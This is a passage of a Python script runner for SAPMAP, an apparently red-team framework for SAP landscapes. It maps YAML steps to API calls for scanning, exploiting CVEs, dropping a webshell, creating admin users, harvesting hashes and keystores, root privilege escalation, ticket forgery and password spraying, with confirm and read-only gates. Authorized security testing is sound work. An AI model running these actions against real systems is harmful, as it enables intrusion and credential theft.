#!/usr/bin/env python3
"""
SAPMAP Script Runner — execute scripted attack scenarios via the API.

Reads a YAML (or JSON) script file and sequentially executes each step
against the running SAPMAP Bottle server. The GUI updates in real-time
as each step runs (nodes appear, exploits fire, connections are drawn).

Usage:
    python3 sapmap.py --script demo_scenario.yaml

Script format (YAML):
    steps:
      - action: add_system
        sid: S4H
        ip: 192.168.2.209
        instance: "00"
      - action: check_gw
        target: S4H
      - action: betrusted
        target: S4H
        attacker_ip: auto
      ...

Supported actions:
    # Core discovery / add
    add_system, set_credentials, scan, standard_scan, deep_scan,
    rfc_system_info, check_default_creds, check_snc, enum_clients,
    client_roles,
    # WebSocket RFC (issue #305) — pre-auth transport detection
    check_wsrfc, check_all_wsrfc, set_wsrfc_override,
    # ABAP vuln checks + exploitation
    check_gw, check_gw_passive, check_ms, check_cve_6287,
    betrusted, betrusted_chain,
    create_user, create_user_via_rfc, retrieve_rfcs, test_rfcs,
    test_rfc_single, download_hashes, download_secstore, download_table,
    import_transport, create_tcpip_dest, cleanup, cleanup_all,
    # ICMAD (CVE-2022-22536)
    check_cve_22536, check_cve_22536_passive,
    icmad_acl_bypass, icmad_heapdump_pull,
    # Java vuln checks + data extraction
    check_cve_31324, check_cve_31324_passive, check_cve_42884,
    java_secstore, extract_java_hashes,
    read_java_destinations, download_java_table, impact_assess_java,
    # Java exploitation (--confirm)
    exploit_cve_31324, exploit_cve_42884, create_user_java,
    # OS execution
    exec_command, sapcontrol_osexecute,
    # Linux + Windows LPE
    check_linux_lpe, exploit_linux_lpe, check_windows_lpe,
    exploit_windows_lpe, lpe,
    # Web Dispatcher / ICM admin
    wd_rediscover, wd_admin_set_credentials, wd_admin_probe_defaults,
    wd_extract_icmauth,
    # MYSAPSSO2 ticket forgery
    forge_ticket, propagate_ticket, forge_and_fanout,
    discover_strustsso2,
    # SSH lateral movement
    ssh_harvest, ssh_test_keys, ssh_plant_key,
    # Business impact + trust chain analysis
    impact_assess, impact_show, impact_export, analyze_chains,
    highlight_chain, play_chain, blast_radius,
    layout, sleep, verify_pp_impersonation,
    read_usrextid, read_oa2c, analyse_capabilities,
    # Node identity / metadata overrides
    set_sid, set_instance_nr, remove_instance, forget_suppression,
    set_type, set_db_type, set_os_type, set_telnet_override,
    set_gw_source_ip, set_snc_name,
    # SAProuter
    set_saprouter, check_router_info, router_scan,
    # SNC client identity (looted PSE, issue #137)
    set_snc_identity,
    # Message Server info disclosure (text/dump ACL — issue #48)
    check_ms_info_disclosure,
    # SAP Cloud Connector
    scc_set_credentials, scc_probe_creds, scc_pull_mappings,
    scc_probe_mappings, scc_extract_keystore, scc_download_hashes,
    scc_lookup_hashes, scc_decrypt_ssfs, harvest_scc,
    harvest_scc_mappings, harvest_scc_ssfs,
    harvest_scc_hashes_via_lpe,
    # BTP — cloud-side enumeration with a stored token
    btp_set_token, btp_enumerate, btp_pull_destinations_for_token,
    btp_test_destination, btp_create_user_on_target,
    # BTP — on-prem → cloud lateral pivot
    harvest_btp_creds, mint_btp_token,
    # Landscape-wide sweeps + AutoPwn
    autopwn, propagate, propagate_all,
    check_all_gw, check_all_ms, check_all_betrusted, check_all_cve_31324,
    check_all_cve_6287, check_all_cve_22536, check_all_router_info,
    check_all_ms_info_disclosure,
    check_all_snc, check_all_vulns,
    # Password spraying (dry_run default; live needs accept_lockout_risk)
    password_spray,
    # Logon-banner secret sweep (pure read, no risk gate)
    scan_logon_banners,
    # State management
    save_state, load_state,
    # Tier 3 evasion (--allow-evasion + --confirm required)
    tier3_arm_death_star, tier3_disarm_death_star,
    # Kernel-proxied cert-auth exploitation (X.509 Type G destinations)
    cert_dest_probe,
    # Issue #85 — host-scoped lock guardrail (scoping)
    lock_host, unlock_host,
    lock_scc, unlock_scc,
    lock_hostcontrol, unlock_hostcontrol,
    lock_btp_subaccount, unlock_btp_subaccount,
    lock_whitelist_add, lock_whitelist_remove,
    # Macros (expanded at load time into multiple sub-steps)
    java_pipeline,            # POST-EX: invasive detect + 4 JSP-drop primitives (--confirm)
    java_pipeline_detect,     # DETECTION-only: all passive, --read-only safe
    abap_pipeline_detect      # DETECTION-only: GW + ICMAD passive, --read-only safe
"""

import json
import logging
import os
import socket
import time
import urllib.request
import urllib.error

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Step → API endpoint mapping
# ---------------------------------------------------------------------------

def _local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 53))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return ""


def _whitelist_scope(step: dict) -> str:
    """Resolve the ``scope`` field for the lock_whitelist_* verbs.

    Accepts either an explicit ``scope: 'session'|'global'|'all'`` or the
    ``global: true/false`` shorthand.  Returns ``''`` when the step is
    quiet about scope — the body field is then omitted and the server
    picks its default (``session`` on add, ``all`` on remove), which
    keeps playbooks written before this follow-up functionally identical.
    """
    # ``str(...)`` first so a YAML author who writes ``scope: 123`` /
    # ``scope: true`` gets a clean "unknown scope" response from the
    # server rather than an AttributeError crash inside _map_step
    # (adversarial-review fix: non-string truthy values survived the
    # ``or ""`` fallback).
    raw = str(step.get("scope") or "").strip().lower()
    if raw:
        return raw
    if step.get("global") is True:
        return "global"
    if step.get("global") is False:
        return "session"
    return ""


def _map_step(step: dict) -> tuple:
    """Map a script step to (method, path, payload).

    Returns (http_method, api_path, json_payload, wait_for_completion).
    """
    action = step.get("action", "").strip().lower()
    target = step.get("target", "").strip()

    if action == "add_system":
        return ("POST", "/api/node/add", {
            "sid": step.get("sid", ""),
            "ip": step.get("ip", ""),
            "instance_nr": str(step.get("instance", "00")),
            "saprouter": step.get("saprouter", ""),
        }, True)

    if action == "set_credentials":
        return ("POST", f"/api/node/{target}/credentials", {
            "username": step.get("username", ""),
            "password": step.get("password", ""),
            "client": str(step.get("client", "001")),
        }, False)

    if action == "check_gw":
        return ("POST", f"/api/node/{target}/check_gw", {}, True)

    if action == "check_gw_passive":
        # Issue #310 PR B — Gateway SAPXPG CVE-2019-0330 detection
        # that STOPS after P2 / F_SAP_INIT: parses the kernel's
        # accept/deny verdict on STARTED_PRG=sapxpg but never runs
        # the P3 whoami probe.  No process spawn on the target.
        # Safe to run in --read-only mode.
        #
        # ⚠️ Invariant (PR B adversarial-review finding #6, pinned
        # inline in sapmap_scanner.check_gw_vulnerable_passive): the
        # passive variant deliberately does NOT set
        # ``node.gw_vulnerable``.  Downstream actions that gate on
        # that flag (autopwn phase2_exploit, propagation chains)
        # will skip this node.  If you need the flag armed, run the
        # invasive ``check_gw`` instead.
        return ("POST", f"/api/node/{target}/check_gw_passive", {}, True)

    if action == "check_ms":
        return ("POST", f"/api/node/{target}/check_ms", {}, True)

    if action == "betrusted":
        ip = step.get("attacker_ip", "auto")
        if ip == "auto":
            ip = _local_ip()
        return ("POST", f"/api/node/{target}/betrusted", {
            "attacker_ip": ip,
            "nilist_wait": step.get("nilist_wait", 30),
        }, True)

    if action == "betrusted_chain":
        ip = step.get("attacker_ip", "auto")
        if ip == "auto":
            ip = _local_ip()
        return ("POST", f"/api/node/{target}/betrusted_chain", {
            "attacker_ip": ip,
            "nilist_wait": step.get("nilist_wait", 30),
            "client": str(step.get("client", "001")),
        }, True)

    if action == "betrusted_stop":
        # Restorative teardown (issue #20): deregister a held rogue AS so
        # the Message Server reaps it.  Not destructive — removes
        # attacker-created MS state, never touches the target otherwise.
        return ("POST", f"/api/node/{target}/betrusted_stop", {}, True)

    if action == "create_user":
        return ("POST", f"/api/node/{target}/create_user", {
            "method": step.get("method", "gw_exploit"),
            "client": str(step.get("client", "001")),
        }, True)

    if action == "retrieve_rfcs":
        # ``auto_probe_cert_auth`` (default True) fires the kernel-
        # proxy primitive against every X.509 destination discovered
        # in the same run.  Playbooks that only want the raw RFCDES
        # rows can pass ``auto_probe_cert_auth: false``.
        return ("POST", f"/api/node/{target}/retrieve_rfcs", {
            "auto_probe_cert_auth": step.get(
                "auto_probe_cert_auth", True),
        }, True)

    if action == "test_rfcs":
        return ("POST", f"/api/node/{target}/test_rfcs", {}, True)

    if action == "download_hashes":
        return ("POST", f"/api/node/{target}/download_hashes", {}, True)

    if action == "download_secstore":
        return ("POST", f"/api/node/{target}/download_secstore", {}, True)

    if action == "resolve_soap_bindings":
        # Issue #376 — resolve live SOAP consumer-proxy endpoints from
        # SOA Manager runtime config via authenticated RFC_READ_TABLE.
        return ("POST", f"/api/node/{target}/resolve_soap_bindings", {}, True)

    if action == "check_tls_posture":
        # Issue #381 — unauthenticated TLS 1.3 / post-quantum (ML-KEM
        # hybrid) posture probe (ClientHello + HelloRetryRequest oracle).
        return ("POST", f"/api/node/{target}/check_tls_posture", {}, True)

    if action == "impact_assess":
        payload = {}
        if step.get("client"):
            payload["client"] = str(step["client"])
        if step.get("scenario"):
            payload["scenario"] = step["scenario"]
        return ("POST", f"/api/node/{target}/impact/assess", payload, True)

    if action == "analyze_chains":
        return ("POST", "/api/actions/analyze_chains", {}, True)

    if action == "highlight_chain":
        return ("HIGHLIGHT_CHAIN", "", {
            "start": step.get("start", ""),
            "end": step.get("end", ""),
            "index": step.get("index", 0),
        }, False)

    if action == "play_chain":
        # Replay a chain hop-by-hop in the GUI kill-chain player (#196).
        # Same selector args as highlight_chain (start/end SID pair or
        # index); the whole chain object is pushed so the player has the
        # per-hop methods + severities.
        return ("PLAY_CHAIN", "", {
            "start": step.get("start", ""),
            "end": step.get("end", ""),
            "index": step.get("index", 0),
        }, False)

    if action == "blast_radius":
        # Flood a node's reachable set in the GUI blast-radius view (#197).
        # mode=forward floods what the node can reach; mode=inverse floods
        # who can reach it (the crown-jewel exposure cone).  GUI-only, like
        # highlight_chain / play_chain.
        sid = (step.get("sid") or step.get("node") or step.get("target")
               or "").strip()
        if not sid:
            raise ValueError("blast_radius requires a 'sid' (the node to flood)")
        mode = (step.get("mode") or "forward").strip().lower()
        if mode not in ("forward", "inverse"):
            raise ValueError(
                f"blast_radius mode must be 'forward' or 'inverse' (got {mode!r})")
        return ("BLAST_RADIUS", "", {"sid": sid, "mode": mode}, False)

    if action == "layout":
        mode = (step.get("mode") or "").strip().lower()
        valid = {"circle", "star", "hierarchy", "stack", "by_stack",
                 "rings", "defense", "defense_rings", "reset"}
        if mode not in valid:
            raise ValueError(
                f"layout requires mode in {sorted(valid)} (got {mode!r})"
            )
        return ("LAYOUT", "", {"mode": mode}, False)

    if action == "check_all_gw":
        return ("POST", "/api/actions/check_all_gw", {}, True)

    if action == "check_all_betrusted":
        ip = step.get("attacker_ip", "auto")
        if ip == "auto":
            ip = _local_ip()
        return ("POST", "/api/actions/check_all_betrusted", {
            "attacker_ip": ip,
        }, True)

    if action == "propagate":
        return ("POST", f"/api/node/{target}/propagate", {}, True)

    if action == "deep_scan":
        return ("POST", f"/api/node/{target}/deep_scan", {}, True)

    if action == "lpe":
        return ("POST", f"/api/node/{target}/lpe", {
            "method": step.get("method"),
        }, True)

    if action == "test_rfc_single":
        return ("POST", f"/api/node/{target}/test_rfc_single", {
            "destination_name": step.get("destination", ""),
        }, True)

    if action == "create_user_via_rfc":
        return ("POST", f"/api/node/{target}/create_user_via_rfc", {
            "destination_name": step.get("destination", ""),
            "target_sid": step.get("target_sid", ""),
        }, True)

    if action == "scan":
        body = {
            "targets": step.get("targets", ""),
            "scan_mode": step.get("mode", "fast"),
            "concurrent_hosts": step.get("concurrent_hosts", 5),
        }
        # Issue #321 — opt-in exhaustive TCP sweep.  Scripted scenarios
        # that want the full-range pass set ``all_ports: true`` (+
        # optional ``port_range`` / ``confirm_slow``) alongside the
        # existing scan keys.  Keys are only emitted when the YAML
        # actually carries them, so existing scenarios stay
        # byte-for-byte identical in the POST body.
        if "all_ports" in step:
            body["all_ports"] = bool(step.get("all_ports", False))
        if "port_range" in step:
            body["port_range"] = str(step.get("port_range", "1-65535"))
        if "confirm_slow" in step:
            body["confirm_slow"] = bool(step.get("confirm_slow", False))
        if "all_ports_threads" in step:
            body["all_ports_threads"] = int(step.get("all_ports_threads", 64))
        if "all_ports_timeout" in step:
            body["all_ports_timeout"] = float(
                step.get("all_ports_timeout", 1.0))
        # #381 — the end-of-scan TLS/PQC posture sweep is ON by default; a
        # scenario can opt out per scan with ``tls_pqc_sweep: false``.  Emitted
        # only when the YAML carries it, so existing scenarios are unchanged.
        if "tls_pqc_sweep" in step:
            body["tls_pqc_sweep"] = bool(step.get("tls_pqc_sweep", True))
        return ("POST", "/api/scan/start", body, True)

    if action == "impact_show":
        return ("IMPACT_SHOW", "", target, False)

    if action == "impact_export":
        scenario = step.get("scenario", "")
        return ("IMPACT_EXPORT", "", {"target": target, "scenario": scenario}, False)

    if action == "sleep":
        return ("SLEEP", "", step.get("seconds", 5), False)

    if action == "check_cve_31324":
        return ("POST", f"/api/node/{target}/check_cve_2025_31324",
                {}, True)

    if action == "check_cve_31324_passive":
        # Issue #310 PR B — CVE-2025-31324 (VisualComposer) detection
        # that sends a single unauth GET to /developmentserver/
        # metadatauploader instead of a POST upload.  Classifies on
        # status + WWW-Authenticate; body hint is required to flag
        # vulnerable (prevents false positives on WebDispatcher
        # catch-all 200 pages).  Never reaches the deserialiser;
        # safe to run in --read-only mode.
        #
        # ⚠️ Invariant (PR B adversarial-review finding #6): this
        # variant deliberately does NOT set
        # ``node.cve_2025_31324_vulnerable``.  Downstream post-ex
        # that gates on the flag (the entire ``java_pipeline`` macro
        # from step 2 onwards, autopwn phase2_exploit) will skip
        # this node.  If you need the flag armed, run the invasive
        # ``check_cve_31324`` first.
        return ("POST",
                f"/api/node/{target}/check_cve_2025_31324_passive",
                {}, True)

    if action == "check_cve_6287":
        return ("POST", f"/api/node/{target}/check_cve_2020_6287",
                {}, True)

    if action == "check_cve_42884":
        # Non-destructive CVE-2025-42884 probe (EP PCM admin WS unauth JNDI
        # injection — SAP Note 3660969).  Java-only; WSDL fetch + JNDI timing
        # oracle, no serialized object sent.
        return ("POST", f"/api/node/{target}/check_cve_2025_42884",
                {}, True)

    if action == "check_all_cve_31324":
        return ("POST", "/api/actions/check_all_cve_31324", {}, True)

    if action == "check_all_cve_42884":
        return ("POST", "/api/actions/check_all_cve_42884", {}, True)

    if action == "check_wsrfc":
        # Non-destructive WebSocket-RFC endpoint probe (issue #305).
        # One HTTP Upgrade handshake per ICM HTTP/HTTPS port on the node,
        # TLS-autodetected.  No credentials sent.
        return ("POST", f"/api/node/{target}/check_wsrfc", {}, True)

    if action == "check_all_wsrfc":
        return ("POST", "/api/actions/check_all_wsrfc", {}, True)

    if action == "set_wsrfc_override":
        # Operator-pinned per-node wsRFC endpoint override.  Accepts a
        # bare path ('/other/rfc') or a full URL ('wss://proxy:443/alt').
        # An empty value or '-' clears.  Optionally ``wsrfc_tls_verify``
        # (bool) toggles TLS cert validation on authenticated wsRFC
        # dials — only set to False for lab targets with self-signed
        # certs (SAPMAP fails closed on TLS by default per issue #238).
        # PR 5f — optional ``wsrfc_disabled`` (bool) pins this node on
        # classic CPIC permanently even when the scanner left a confirmed
        # wsRFC endpoint.  Mirrors the GUI ctx-menu "Disable wsRFC for
        # this host" action; needed for scripted engagements where the
        # operator decides a wsRFC-capable node should stay CPIC-only.
        # PR 5g — optional ``wsrfc_opt_in`` (bool) is the per-node
        # OPT-IN for wsRFC.  Default False (classic CPIC is the default
        # transport); scripted engagements set this to True when they
        # want wsRFC on a specific node.
        body = {"wsrfc_override": step.get("wsrfc_override", "")}
        if "wsrfc_tls_verify" in step and step["wsrfc_tls_verify"] is not None:
            body["wsrfc_tls_verify"] = step["wsrfc_tls_verify"]
        if "wsrfc_disabled" in step and step["wsrfc_disabled"] is not None:
            body["wsrfc_disabled"] = step["wsrfc_disabled"]
        if "wsrfc_opt_in" in step and step["wsrfc_opt_in"] is not None:
            body["wsrfc_opt_in"] = step["wsrfc_opt_in"]
        # PR 5g follow-up (2026-12-14 mutex invariant): enforce
        # mutual exclusion client-side so a scripted engagement that
        # sets one flag without the paired clear cannot land in the
        # (opt_in=True, disabled=True) inconsistency the ctx-menu fix
        # closed for the GUI.  If the YAML author sets BOTH explicitly
        # we honor it verbatim — that's deliberate operator intent.
        _d = body.get("wsrfc_disabled")
        _o = body.get("wsrfc_opt_in")
        _d_on = _d is True or (isinstance(_d, str) and _d.strip().lower() in ("1", "true", "yes", "on"))
        _o_on = _o is True or (isinstance(_o, str) and _o.strip().lower() in ("1", "true", "yes", "on"))
        if _o_on and "wsrfc_disabled" not in body:
            body["wsrfc_disabled"] = False
        if _d_on and "wsrfc_opt_in" not in body:
            body["wsrfc_opt_in"] = False
        return ("POST", f"/api/node/{target}/set_wsrfc_override", body, True)

    if action == "java_secstore":
        return ("POST", f"/api/node/{target}/java_secstore", {}, True)

    if action == "extract_java_hashes":
        return ("POST", f"/api/node/{target}/extract_java_hashes", {}, True)

    if action == "read_java_destinations":
        return ("POST", f"/api/node/{target}/read_java_destinations",
                {}, True)

    if action == "download_java_table":
        table = (step.get("table") or "").strip()
        if not table:
            raise ValueError("download_java_table requires `table`")
        payload = {
            "table":  table,
            "fields": step.get("fields", "*"),
            "where":  step.get("where", ""),
        }
        if step.get("max_rows"):
            payload["max_rows"] = int(step["max_rows"])
        return ("POST", f"/api/node/{target}/download_java_table",
                payload, True)

    if action == "impact_assess_java":
        return ("POST", f"/api/node/{target}/impact_assess_java",
                {}, True)

    if action == "exploit_cve_31324":
        mode = (step.get("mode") or "command").strip().lower()
        payload = {"mode": mode}
        if mode == "command":
            cmd = (step.get("command") or "").strip()
            if not cmd:
                raise ValueError("exploit_cve_31324 mode=command requires "
                                 "`command`")
            payload["command"] = cmd
        return ("POST", f"/api/node/{target}/exploit_cve_2025_31324",
                payload, True)

    if action == "exploit_cve_42884":
        # CVE-2025-42884 (EP PCM JNDI → RMI).  Destructive — needs --confirm.
        #   mode: "dropshell" (default) writes + verifies a JSP webshell so
        #         the OS Console / File Browser / Create-User paths get
        #         CAPTURED output (Windows targets only); "command" fires one
        #         blind OS command via the JNDI→RMI gadget (no stdout unless a
        #         webshell is already dropped).
        #   Optional: command (mode=command), listener_host, listener_port
        #             (attacker JRMP endpoint the target dials back to).
        mode = (step.get("mode") or "dropshell").strip().lower()
        payload = {"mode": mode}
        if mode == "command":
            cmd = (step.get("command") or "").strip()
            if not cmd:
                raise ValueError("exploit_cve_42884 mode=command requires "
                                 "`command`")
            payload["command"] = cmd
        if step.get("listener_host"):
            payload["listener_host"] = str(step["listener_host"]).strip()
        if step.get("listener_port"):
            payload["listener_port"] = step["listener_port"]
        return ("POST", f"/api/node/{target}/exploit_cve_2025_42884",
                payload, True)

    if action == "create_user_java":
        password = (step.get("password") or "").strip()
        if not password:
            raise ValueError("create_user_java requires `password`")
        payload = {
            "username": (step.get("username") or "SAPMAP00").strip(),
            "password": password,
            "group":    (step.get("group") or "Administrators").strip(),
            "method":   (step.get("method") or "auto").strip(),
        }
        return ("POST", f"/api/node/{target}/create_user_java",
                payload, True)

    # -----------------------------------------------------------------
    # SAProuter actions
    # -----------------------------------------------------------------
    if action == "set_saprouter":
        # Attach a router prefix to a node so subsequent ops tunnel through it.
        # Usage:  - action: set_saprouter
        #           target: S4H
        #           saprouter: "/H/192.168.2.209/S/3299"
        return ("POST", f"/api/node/{target}/set_saprouter", {
            "saprouter": (step.get("saprouter") or "").strip(),
        }, False)

    # -----------------------------------------------------------------
    # SNC client identity (issue #137) — select a looted PSE from the
    # wallet as the active SNC client identity, or clear it to revert to
    # the operator posture.  The wallet is populated by the forge chain
    # (a PSE looted in an earlier step).  Not DESTRUCTIVE: identity
    # selection opens no socket and runs no exploit.
    # -----------------------------------------------------------------
    if action == "set_snc_identity":
        # Usage (ACTIVATE by wallet cred_id — the canonical selector):
        #   - action: set_snc_identity
        #     cred_id: "S4H:SAPSYS"
        # Usage (ACTIVATE by source SID — convenience; errors on ambiguity):
        #   - action: set_snc_identity
        #     source_sid: S4H
        # Usage (CLEAR — revert to the operator posture):
        #   - action: set_snc_identity
        #     cred_id: ""
        return ("POST", "/api/snc/wallet/activate", {
            "cred_id": (step.get("cred_id") or "").strip(),
            "source_sid": (step.get("source_sid") or "").strip().upper(),
        }, False)

    if action == "set_sid":
        # Rename a node's SID (rewires every reference — connections,
        # created users, forged tickets, secstore entries, etc.).  Most
        # common use in scripts: replace a placeholder SID (RFCDISC_,
        # BTPDISC_, hostname-derived guess like "NCM") with the real
        # three-char SID once the operator knows it.
        # Usage:  - action: set_sid
        #           target: RFCDISC_10_10_1_12
        #           new_sid: SJ1
        new_sid = (step.get("new_sid") or step.get("sid")
                    or "").strip().upper()
        if not (len(new_sid) == 3 and new_sid.isalnum()):
            raise ValueError(
                f"set_sid: new_sid must be 3 alphanumeric chars "
                f"(got {new_sid!r})")
        return ("POST", f"/api/node/{target}/set_sid", {
            "new_sid": new_sid,
        }, False)

    if action == "set_instance_nr":
        # Set (or override) a node's two-digit SAP instance number.
        # Backfills the conventional per-instance ports (32NN dispatcher,
        # 33NN gateway, 36NN MS, 80NN ICM) so GW / RFC / MS actions
        # unlock without a full port scan.
        # Usage:  - action: set_instance_nr
        #           target: S4H
        #           instance_nr: "00"
        inst = (step.get("instance_nr")
                or step.get("instance") or "").strip()
        if not (len(inst) == 2 and inst.isdigit()):
            raise ValueError(
                f"set_instance_nr: instance_nr must be two digits "
                f"(got {inst!r})")
        return ("POST", f"/api/node/{target}/set_instance_nr", {
            "instance_nr": inst,
        }, False)

    if action == "remove_instance":
        # Issue #92 — durably remove a wrongly-attributed / irrelevant
        # instance from a node.  The nr is suppressed so later scans
        # (this run or future ones) won't re-add it.  A local map edit
        # that never touches the target → non-destructive.
        # Usage:  - action: remove_instance
        #           target: S4H
        #           instance_nr: "04"
        inst = (step.get("instance_nr")
                or step.get("instance") or "").strip()
        if not inst:
            raise ValueError("remove_instance: instance_nr required")
        return ("POST", f"/api/node/{target}/remove_instance", {
            "instance_nr": inst,
        }, False)

    if action == "forget_suppression":
        # Issue #92 follow-up — clear the suppression record (ban +
        # cached row) for an instance nr without restoring anything.
        # After forget, a later scan is free to re-discover this NN
        # from scratch.  Use this when the original removal was for a
        # MIS-ATTRIBUTED instance and you want a fresh discovery pass
        # (as opposed to 'set_instance_nr', which re-asserts the nr
        # and keeps the cached row).  Local map edit → non-destructive.
        # Usage:  - action: forget_suppression
        #           target: S4H
        #           instance_nr: "01"
        inst = (step.get("instance_nr")
                or step.get("instance") or "").strip()
        if not inst:
            raise ValueError("forget_suppression: instance_nr required")
        return ("POST", f"/api/node/{target}/forget_suppression", {
            "instance_nr": inst,
        }, False)

    if action == "check_router_info":
        # CVE-2017-12636 / ROUTER_ADM info leak probe on a SAProuter node.
        return ("POST", f"/api/node/{target}/check_router_info", {}, True)

    if action == "check_ms_info_disclosure":
        # MS text/dump info leak probe on the Message Server HTTP port
        # (81NN).  Vulnerable when ms/acl_info + ms/HTTP/acl_info are
        # unset — the endpoint returns the full ms/* profile and the
        # kernel build identity to anyone.  Raw dumps land in
        # loot/msinfo/ and a HIGH finding is raised (issue #48).
        return ("POST",
                f"/api/node/{target}/check_ms_info_disclosure", {}, True)

    if action == "router_scan":
        # Scan internal hosts through a SAProuter node.
        #   target:       SID of the SAProuter node
        #   targets:      "192.168.2.0/24" or "192.168.2.10-20" or ""
        #                 (empty ⇒ auto-extract from prior router_info probe)
        #   auto_targets: bool (defaults True when targets is empty)
        #   inst_from/to: SAP instance-number range (default 0..10)
        #   mode:         "sap" (default) or "full" (adds HANA + JAVA)
        #   concurrency:  parallel probes (default 10)
        #   timeout:      per-probe socket timeout (default 5s)
        payload = {
            "targets":     (step.get("targets") or "").strip(),
            "inst_from":   int(step.get("inst_from", 0)),
            "inst_to":     int(step.get("inst_to", 10)),
            "mode":        (step.get("mode") or "sap").strip(),
            "concurrency": int(step.get("concurrency", 10)),
            "timeout":     float(step.get("timeout", 5.0)),
        }
        if "auto_targets" in step:
            payload["auto_targets"] = bool(step["auto_targets"])
        return ("POST", f"/api/node/{target}/router_scan", payload, True)

    # ── SAP Cloud Connector actions ─────────────────────────────────────
    # All scc_* actions use target as the SCC host (IP or hostname).
    # All node_scc_* actions use target as the SAP node SID.

    if action == "scc_set_credentials":
        # Store SCC admin credentials for future pulls.
        #   target:   SCC host (e.g. "192.168.2.167")
        #   username: SCC admin username (default "Administrator")
        #   password: SCC admin password
        return ("POST", f"/api/scc/{target}/set_credentials", {
            "username": step.get("username", "Administrator"),
            "password": step.get("password", ""),
        }, False)

    if action == "scc_probe_creds":
        # Probe SCC default credentials (Administrator/manage).
        #   target: SCC host
        return ("POST", f"/api/scc/{target}/probe_creds", {}, True)

    if action == "scc_pull_mappings":
        # Pull cloud→on-prem mappings via SCC admin REST API.
        #   target:   SCC host
        #   username: SCC admin username
        #   password: SCC admin password
        return ("POST", f"/api/scc/{target}/pull_mappings", {
            "username": step.get("username", "Administrator"),
            "password": step.get("password", ""),
        }, True)

    if action == "scc_probe_mappings":
        # TCP/HTTP smoke-test every SCC mapping to check backend reachability.
        #   target: SCC host
        return ("POST", f"/api/scc/{target}/probe_mappings", {}, True)

    if action == "scc_extract_keystore":
        # Pull full SCC backup zip, extract keystores, decrypt SSFS.
        # This is the crown-jewels action — add to DESTRUCTIVE_ACTIONS.
        #   target:          SCC host
        #   username:        SCC admin username
        #   password:        SCC admin password
        #   backup_password: zip encryption password (defaults to password)
        return ("POST", f"/api/scc/{target}/extract_keystore", {
            "username":        step.get("username", "Administrator"),
            "password":        step.get("password", ""),
            "backup_password": step.get("backup_password",
                                        step.get("password", "")),
        }, True)

    if action == "scc_download_hashes":
        # Download SCC password hashes (users.xml) via OS-exec / zip / REST.
        #   target: SCC host
        return ("POST", f"/api/scc/{target}/download_user_hashes", {}, True)

    if action == "scc_lookup_hashes":
        # Look up SCC hashes against hashes.com rainbow tables.
        # api_key is optional — falls back to settings.local.json.
        #   target:  SCC host
        #   api_key: hashes.com API key (optional)
        #   hashes:  list of {username, hash_hex, algorithm} (optional;
        #            if omitted the route reads from the SCC node state)
        payload = {}
        if step.get("api_key"):
            payload["api_key"] = step["api_key"]
        if step.get("hashes"):
            payload["hashes"] = step["hashes"]
        return ("POST", f"/api/scc/{target}/lookup_hashes_online",
                payload, True)

    if action == "scc_decrypt_ssfs":
        # Decrypt SSFS_SCC blob from a previously extracted backup zip.
        #   target: SCC host
        return ("POST", f"/api/scc/{target}/decrypt_ssfs", {}, True)

    if action == "harvest_scc":
        # Post-RCE SCC harvest from a pwned SAP node (ARP sweep, keystore
        # bundle exfil, etc.).  Requires OS-exec on the target SAP node.
        #   target: SAP node SID (not SCC host)
        return ("POST", f"/api/node/{target}/harvest_scc", {}, True)

    if action == "harvest_scc_mappings":
        # Read SCC backends.xml directly via OS-exec on co-located SAP node.
        #   target: SAP node SID
        return ("POST", f"/api/node/{target}/harvest_scc_mappings", {}, True)

    if action == "harvest_scc_ssfs":
        # Read on-host SSFS_SCC.KEY/.DAT via OS-exec, decrypt secrets.
        #   target: SAP node SID (node co-located with SCC)
        return ("POST", f"/api/node/{target}/harvest_scc_ssfs", {}, True)

    if action in ("check_linux_lpe", "check_copyfail"):
        # Probe Linux root LPE viability (Copy Fail + Dirty Frag).
        # ``check_copyfail`` is the legacy alias kept for older scripts.
        #   target: SAP node SID (must have OS-exec path, Linux only)
        return ("POST", f"/api/node/{target}/check_linux_lpe", {}, True)

    if action in ("exploit_linux_lpe", "exploit_copyfail"):
        # Execute a shell command as root using the best-available
        # Linux LPE technique (Copy Fail when viable, otherwise Dirty
        # Frag).  ``exploit_copyfail`` is the legacy alias kept for
        # older scripts.
        #   target:  SAP node SID
        #   command: shell command to run as root (default: "id")
        return ("POST", f"/api/node/{target}/exploit_linux_lpe", {
            "command": step.get("command", "id"),
        }, True)

    # --- BTP (cloud) actions ----------------------------------------------
    # Two directions:
    #   * cloud → on-prem: paste a BTP token, enumerate the cloud
    #     topology, capture cleartext destinations on the bound
    #     subaccount, walk down to ABAP/Java targets.
    #   * on-prem → cloud (reverse pivot): mine a pwned ABAP system's
    #     stored creds (SM59 destinations / OA2C OAuth client config /
    #     RSECTAB / Java SecStoreFS), exchange them at XSUAA for a BTP
    #     token, then run the cloud-side enumeration on top.

    if action == "btp_set_token":
        # Store a BTP access token in process memory for later
        # enumerate / pull-destinations calls.
        #   region: BTP region (eu10 / eu10-004 / us10 / …); when
        #           omitted the runner extracts it from the token's
        #           iss claim server-side.
        #   token:  the JWT access token (or path:<file> to read it
        #           from disk so secrets don't show up in script YAML)
        return ("POST", "/api/btp/set_token", {
            "region": step.get("region", ""),
            "token": _read_token(step.get("token", "")),
        }, True)

    if action == "btp_enumerate":
        # Kind-aware enumeration over a stored BTP token: for cf
        # tokens this surfaces orgs / spaces / apps / service
        # instances + escalation hints; for subaccount-admin tokens
        # it walks every subaccount + SCC mapping; for destination-
        # service tokens it surfaces the bound subaccount and the
        # operator runs btp_pull_destinations_for_token next.
        #   region: which stored token to use
        return ("POST", "/api/btp/enumerate", {
            "region": step.get("region", ""),
        }, True)

    if action == "btp_pull_destinations_for_token":
        # For a destination-service-scoped token, pull every
        # destination on the bound subaccount and link cleartext
        # creds to on-prem SAPNodes.  Auto-fires Standard Scan on
        # any newly-materialised BTPDISC_* placeholder.
        #   region: which stored token to use
        return ("POST", "/api/btp/pull_destinations_for_token", {
            "region": step.get("region", ""),
        }, True)

    if action == "btp_test_destination":
        # Test a synthetic BTP→on-prem edge with the captured
        # cleartext credential.  HTTP basic-auth probe + (when the
        # target is ABAP) a direct RFC profile fetch incl. SAP_ALL.
        #   source_sid:       BTP:<uuid8> sentinel from the linker
        #   destination_name: synthetic BTP:<uuid8>::<dest_name>
        return ("POST", "/api/btp/test_destination", {
            "source_sid": step.get("source_sid", ""),
